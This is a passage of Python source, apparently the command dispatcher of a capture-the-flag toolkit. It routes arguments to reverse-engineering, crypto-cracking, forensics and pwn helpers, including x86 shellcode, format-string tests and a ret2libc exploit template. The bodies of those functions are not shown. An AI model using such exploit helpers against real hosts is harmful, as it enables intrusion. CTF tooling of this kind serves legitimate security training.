        r = ReverseEng()
        if args.action == "strings":
            r.extract_strings(args.file, args.minlen)
        elif args.action == "info":
            r.file_info(args.file)
        elif args.action == "disasm":
            r.disasm_bytes(args.hex, args.arch)
        elif args.action == "hints":
            r.decompile_hint(args.file)

    elif args.module == "crypto":
        c = Crypto()
        if args.action == "decode":
            c.auto_decode(args.data)
        elif args.action == "hashid":
            c.hash_identify(args.data)
        elif args.action == "hash":
            c.hash_data(args.data)
        elif args.action == "xor":
            c.xor_crack(args.data, args.keylen)
        elif args.action == "rsa_factor":
            c.rsa_factor_small(args.n)
        elif args.action == "vigenere":
            c.vigenere_crack(args.data, args.key)

    elif args.module == "pwn":
        pw = Pwn()
        if args.action == "cyclic":
            pw.cyclic(args.length)
        elif args.action == "find":
            val = int(args.value, 0) if args.value.startswith("0x") else args.value
            pw.cyclic_find(val)
        elif args.action == "shellcode":
            pw.shellcode_x86()
        elif args.action == "fmtstr":
            pw.format_string_test()
        elif args.action == "template":
            pw.ret2libc_template(args.binary, args.ip, args.port)

    elif args.module == "forensics":
        f = Forensics()
        if args.action == "hexdump":
            f.hex_dump(args.file)
        elif args.action == "steg":
            f.steg_hints(args.file)
        elif args.action == "carve":
            f.carve_file(args.file)
        elif args.action == "pcap":
            f.pcap_extract_strings(args.file)
        elif args.action == "flag":
            pat = args.pattern or r'[A-Za-z0-9_]{2,10}\{[^}]{3,50}\}'
            f.find_flags(args.file, pat)

if __name__ == "__main__":
    main()